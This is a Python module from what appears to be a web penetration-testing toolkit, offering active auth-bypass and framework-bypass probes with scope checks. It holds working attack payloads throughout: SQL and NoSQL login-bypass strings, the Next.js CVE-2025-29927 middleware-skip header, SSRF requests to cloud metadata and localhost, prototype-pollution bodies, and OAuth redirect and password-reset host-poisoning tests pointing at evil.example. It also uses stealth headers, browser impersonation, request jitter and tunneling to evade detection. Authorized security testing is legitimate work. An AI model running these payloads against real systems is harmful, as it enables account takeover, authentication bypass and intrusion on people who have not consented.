"""Auth / login bypass + framework bypass tools (scope-locked, tunneled).

login_bypass, middleware_subrequest_bypass (CVE-2025-29927), nextjs_image_ssrf,
proto_pollution, oauth_probe, passwreset_probe. Every request goes through safehttp
(pinned, Chrome-impersonated, tunneled) and every URL is scope-checked. Active: these send
login attempts / payloads -- run them on authorized targets only.
"""
import json as _json
import secrets as _secrets
from urllib.parse import urlparse, quote

from .. import safehttp, stealth
from ..config import HTTP_TIMEOUT
from ..scope_guard import OutOfScope, check


def _base(target):
    u = urlparse(target if "://" in target else "http://" + target)
    return (u.scheme or "https") + "://" + u.netloc


def _c(target):
    return safehttp.client(target, timeout=HTTP_TIMEOUT, follow_redirects=False, headers=stealth.headers())


def _enc(s):
    return quote(s, safe="")


def _mget(c, url, hdr=None):
    try:
        check(url)
    except OutOfScope:
        return None
    try:
        stealth.jitter()
        return c.get(url, follow_redirects=False, headers=hdr)
    except Exception:
        return None


def _fallback(c, base):
    """GET a random path to learn the catch-all/404 signature (status, len)."""
    r = _mget(c, base + "/" + _secrets.token_hex(8))
    if r is None:
        return (None, None)
    return (r.status_code, len(r.content))


def _fallback_post(c, base):
    try:
        check(base)
        stealth.jitter()
        r = c.post(base + "/" + _secrets.token_hex(8), json={"x": 1},
                   headers=stealth.headers({"content-type": "application/json"}))
        return (r.status_code, len(r.content))
    except Exception:
        return (None, None)


def _is_real(r, fb):
    """True if r is a genuine endpoint, not the catch-all/404 page fb."""
    if r is None or r.status_code == 404:
        return False
    if fb[0] is None:
        return True
    if r.status_code != fb[0]:
        return True
    if fb[1] and abs(len(r.content) - fb[1]) > max(200, int(fb[1] * 0.15)):
        return True
    return False



_SQLI = ["' OR '1'='1", "' OR '1'='1'-- -", "admin'-- -", "' OR 1=1-- -",
         '" OR "1"="1', "') OR ('1'='1", "' OR ''='"]
_NOSQL = [{"$ne": None}, {"$gt": ""}, {"$regex": ".*"}]


def _looks_auth(r, base_sig):
    """Heuristic: does this response look more 'logged in' than the wrong-cred baseline?"""
    if r.status_code in (301, 302, 303, 307, 308):
        loc = r.headers.get("location", "").lower()
        if loc and not any(k in loc for k in ("login", "error", "invalid", "signin", "sign-in")):
            return True
    has_cookie = any(k.lower() == "set-cookie" for k in r.headers.keys())
    sig = (r.status_code, len(r.content))
    if has_cookie and r.status_code < 400 and sig != base_sig:
        return True
    if r.status_code == 200 and base_sig[0] != 200 and sig != base_sig:
        return True
    return False


def login_bypass(target, endpoint="/login", user_field="email", pass_field="password"):
    """ACTIVE: probe a login endpoint with SQLi / NoSQL / type-juggling auth-bypass payloads and
    compare against a wrong-credential baseline. A success-like response = possible auth bypass.
    Scope-locked, tunneled. Authorized targets only."""
    check(target)
    base = _base(target)
    endpoint = (endpoint or "/login").strip()
    url = base + endpoint
    check(url)
    uf = (user_field or "email").strip()
    pf = (pass_field or "password").strip()
    out = {"base": base, "endpoint": endpoint, "fields": [uf, pf]}
    with _c(target) as c:
        def _post(body, ct="json"):
            try:
                check(url)
                stealth.jitter()
                if ct == "json":
                    return c.post(url, json=body, headers=stealth.headers({"content-type": "application/json"}))
                return c.post(url, data=body, headers=stealth.headers({"content-type": "application/x-www-form-urlencoded"}))
            except Exception:
                return None
        base_r = _post({uf: "wronguser@example.com", pf: "wrongpass_" + "x" * 6})
        base_sig = (base_r.status_code, len(base_r.content)) if base_r is not None else (None, None)
        out["fail_baseline"] = {"status": base_sig[0], "len": base_sig[1]}
        hits = []
        for p in _SQLI:
            for ct in ("json", "form"):
                r = _post({uf: p, pf: p}, ct)
                if r is not None and _looks_auth(r, base_sig):
                    hits.append({"type": "sqli", "payload": p, "ct": ct, "status": r.status_code, "len": len(r.content)})
        for p in _NOSQL:
            r = _post({uf: p, pf: p}, "json")
            if r is not None and _looks_auth(r, base_sig):
                hits.append({"type": "nosql", "payload": str(p), "status": r.status_code, "len": len(r.content)})
        for jug in ([], True, {}, {"$ne": None}):
            r = _post({uf: "admin@example.com", pf: jug}, "json")
            if r is not None and _looks_auth(r, base_sig):
                hits.append({"type": "type-juggle", "payload": str(jug), "status": r.status_code, "len": len(r.content)})
    out["hits"] = hits
    out["verdict"] = "possible-bypass" if hits else "holds"
    out["note"] = ("A crafted login payload beat the wrong-cred baseline -- possible auth bypass; confirm you actually get a session."
                   if hits else "No payload produced a success-like response vs the wrong-cred baseline.")
    return out

_PROT = ["/dashboard", "/admin", "/account", "/settings"]
_SUBREQ_VALS = ("middleware", "src/middleware", "pages/_middleware",
                "middleware:middleware:middleware:middleware:middleware",
                "src/middleware:src/middleware:src/middleware:src/middleware:src/middleware")


def middleware_subrequest_bypass(target, path=""):
    """ACTIVE: Next.js middleware auth bypass via the x-middleware-subrequest header
    (CVE-2025-29927). If a normally-gated page returns 200 with the header set, middleware
    (incl. auth) was skipped. Scope-locked, tunneled."""
    check(target)
    base = _base(target)
    paths = [path.strip()] if path and path.strip() else _PROT
    out = {"base": base, "cve": "CVE-2025-29927 (x-middleware-subrequest)"}
    res = []
    with _c(target) as c:
        for pth in paths:
            clean = _mget(c, base + pth)
            cs = clean.status_code if clean is not None else None
            for val in _SUBREQ_VALS:
                r = _mget(c, base + pth, hdr={"x-middleware-subrequest": val})
                if r is None:
                    continue
                bypass = cs in (301, 302, 303, 307, 308, 401, 403) and r.status_code == 200
                if bypass or (cs is not None and r.status_code != cs):
                    res.append({"path": pth, "header": val[:48], "clean_status": cs,
                                "status": r.status_code, "bypass": bool(bypass)})
    out["results"] = res
    out["bypassed"] = [x for x in res if x["bypass"]]
    out["verdict"] = "VULNERABLE" if out["bypassed"] else "not-vulnerable"
    out["note"] = ("x-middleware-subrequest skipped the middleware -- a gated page served 200 (CVE-2025-29927). Upgrade Next.js."
                   if out["bypassed"] else "The subrequest-header bypass did not work (patched, or middleware not used for auth).")
    return out


def nextjs_image_ssrf(target):
    """ACTIVE: probe /_next/image?url= for SSRF -- does the optimizer fetch internal/metadata
    URLs? 200 w/ content on an internal URL = possible SSRF. Scope-locked, tunneled."""
    check(target)
    base = _base(target)
    out = {"base": base, "endpoint": "/_next/image"}
    probes = []
    fb = (None, None)
    with _c(target) as c:
        fb = _fallback(c, base)
        for label, u in (("self", base + "/favicon.ico"), ("external", "https://example.com/x.png"),
                         ("metadata", "http://169.254.169.254/latest/meta-data/"), ("localhost", "http://127.0.0.1/")):
            r = _mget(c, base + "/_next/image?url=" + _enc(u) + "&w=640&q=75")
            if r is not None:
                probes.append({"case": label, "status": r.status_code, "len": len(r.content),
                               "ctype": r.headers.get("content-type", "")[:40]})
    out["probes"] = probes
    out["fallback"] = {"status": fb[0], "len": fb[1]}
    selfp = [x for x in probes if x["case"] == "self"]
    present = any("image" in x["ctype"] for x in probes) or \
        any(x["status"] in (400, 403, 500) and (x["status"] != fb[0] or (fb[1] and abs(x["len"] - fb[1]) > 200)) for x in selfp)
    ssrf = [x for x in probes if x["case"] in ("metadata", "localhost") and x["status"] == 200
            and "html" not in x["ctype"] and (x["status"] != fb[0] or (fb[1] and abs(x["len"] - fb[1]) > 200))]
    out["endpoint_present"] = bool(present)
    out["possible_ssrf"] = ssrf if present else []
    out["verdict"] = ("possible-ssrf" if (present and ssrf) else ("not-vulnerable" if present else "no-image-endpoint"))
    out["note"] = ("/_next/image fetched an internal/metadata URL as real content -- possible SSRF; confirm the body."
                   if (present and ssrf) else
                   ("No /_next/image endpoint here (responses are the catch-all page)." if not present
                    else "Image endpoint present but internal URLs were rejected (allowlist enforced)."))
    return out


_PP = [{"__proto__": {"zz": "1"}},
       {"constructor": {"prototype": {"zz": "1"}}}]


def proto_pollution(target, endpoint=""):
    """ACTIVE: send __proto__ / constructor.prototype payloads to JSON endpoints. A 500 or
    changed behavior can indicate server-side prototype pollution (Node). Scope-locked."""
    check(target)
    base = _base(target)
    eps = [endpoint.strip()] if endpoint and endpoint.strip() else ["/api/user", "/api/account", "/api/profile", "/api/settings"]
    out = {"base": base}
    res = []
    with _c(target) as c:
        fbp = _fallback_post(c, base)
        for ep in eps:
            url = base + ep
            try:
                check(url)
                stealth.jitter()
                bre = c.post(url, json={"x": 1}, headers=stealth.headers({"content-type": "application/json"}))
            except Exception:
                continue
            if bre is None or not _is_real(bre, fbp) or bre.status_code >= 500:
                continue  # endpoint absent, catch-all, or errors on everything -- no clean signal
            for payload in _PP:
                try:
                    check(url)
                    stealth.jitter()
                    r = c.post(url, json=payload, headers=stealth.headers({"content-type": "application/json"}))
                    if r.status_code >= 500 or r.status_code != bre.status_code:
                        res.append({"endpoint": ep, "payload": list(payload.keys())[0], "status": r.status_code,
                                    "baseline_status": bre.status_code, "server_error": r.status_code >= 500,
                                    "behavior_change": r.status_code != bre.status_code})
                except Exception:
                    pass
    out["probes"] = res
    out["server_errors"] = [x for x in res if x["server_error"]]
    out["verdict"] = ("possible-pp" if res else "no-endpoints")
    out["note"] = "Sent __proto__/constructor.prototype to real endpoints. A 500 or changed follow-up behavior is the real signal -- verify manually."
    return out

def oauth_probe(target):
    """ACTIVE: discover OIDC/OAuth endpoints and test redirect_uri validation -- if an evil
    redirect_uri is echoed into the authorize redirect, that's open-redirect / token theft.
    Scope-locked, tunneled."""
    check(target)
    base = _base(target)
    out = {"base": base}
    with _c(target) as c:
        disco = _mget(c, base + "/.well-known/openid-configuration")
        cfg = None
        if disco is not None and disco.status_code == 200 and "json" in disco.headers.get("content-type", ""):
            try:
                cfg = _json.loads(disco.text)
            except Exception:
                cfg = None
        out["oidc_discovery"] = bool(cfg and cfg.get("authorization_endpoint"))
        auth_ep = (cfg or {}).get("authorization_endpoint") if cfg else None
        fb = _fallback(c, base)
        endpoints = []
        for p in ("/oauth/authorize", "/authorize", "/api/auth/authorize", "/connect/authorize", "/oauth2/authorize"):
            r = _mget(c, base + p)
            if _is_real(r, fb) and r.status_code < 500:
                endpoints.append({"path": p, "status": r.status_code})
        out["authorize_endpoints"] = endpoints
        test_ep = auth_ep if (auth_ep and auth_ep.startswith(base)) else (base + endpoints[0]["path"] if endpoints else None)
        if test_ep:
            evil = "https://evil.example/cb"
            q = "?client_id=test&response_type=code&scope=openid&state=x&redirect_uri=" + _enc(evil)
            r = _mget(c, test_ep + q)
            loc = r.headers.get("location", "") if r is not None else ""
            out["redirect_uri_test"] = {"status": r.status_code if r is not None else None,
                                        "evil_accepted": "evil.example" in loc}
            if "evil.example" in loc:
                out["verdict"] = "weak-redirect-uri"
    out.setdefault("verdict", "no-oauth" if not out.get("authorize_endpoints") and not out.get("oidc_discovery") else "review")
    out["note"] = "Checks OIDC discovery + authorize endpoints + whether an evil redirect_uri is accepted (token theft). Verify state/nonce handling by hand."
    return out


def passwreset_probe(target, endpoint="", email=""):
    """ACTIVE: probe password-reset endpoints for X-Forwarded-Host reflection (poisoned reset
    links = account takeover). Confirm by checking the reset email's link host. Scope-locked."""
    check(target)
    base = _base(target)
    eps = [endpoint.strip()] if endpoint and endpoint.strip() else [
        "/api/auth/forgot-password", "/api/forgot-password", "/forgot-password",
        "/api/password/reset", "/reset-password", "/api/auth/reset", "/api/auth/forgot"]
    em = (email or "test@example.com").strip()
    out = {"base": base, "email": em}
    found = []
    with _c(target) as c:
        fbp = _fallback_post(c, base)
        for ep in eps:
            url = base + ep
            try:
                check(url)
                stealth.jitter()
                r = c.post(url, json={"email": em},
                           headers=stealth.headers({"content-type": "application/json",
                                                    "x-forwarded-host": "evil.example"}))
                if r is not None and _is_real(r, fbp) and r.status_code < 500:
                    found.append({"endpoint": ep, "status": r.status_code,
                                  "host_reflected": "evil.example" in (r.text[:5000] if r.text else "")})
            except Exception:
                pass
    out["endpoints"] = found
    out["host_injection"] = [x for x in found if x.get("host_reflected")]
    out["verdict"] = "host-injection" if out["host_injection"] else ("no-injection" if found else "no-endpoint")
    out["note"] = "Tests reset endpoints for X-Forwarded-Host reflection (poisoned reset links -> account takeover). The host usually lands in the reset EMAIL, not the response -- check the email to confirm. Also compare valid vs invalid email responses for user enumeration."
    return out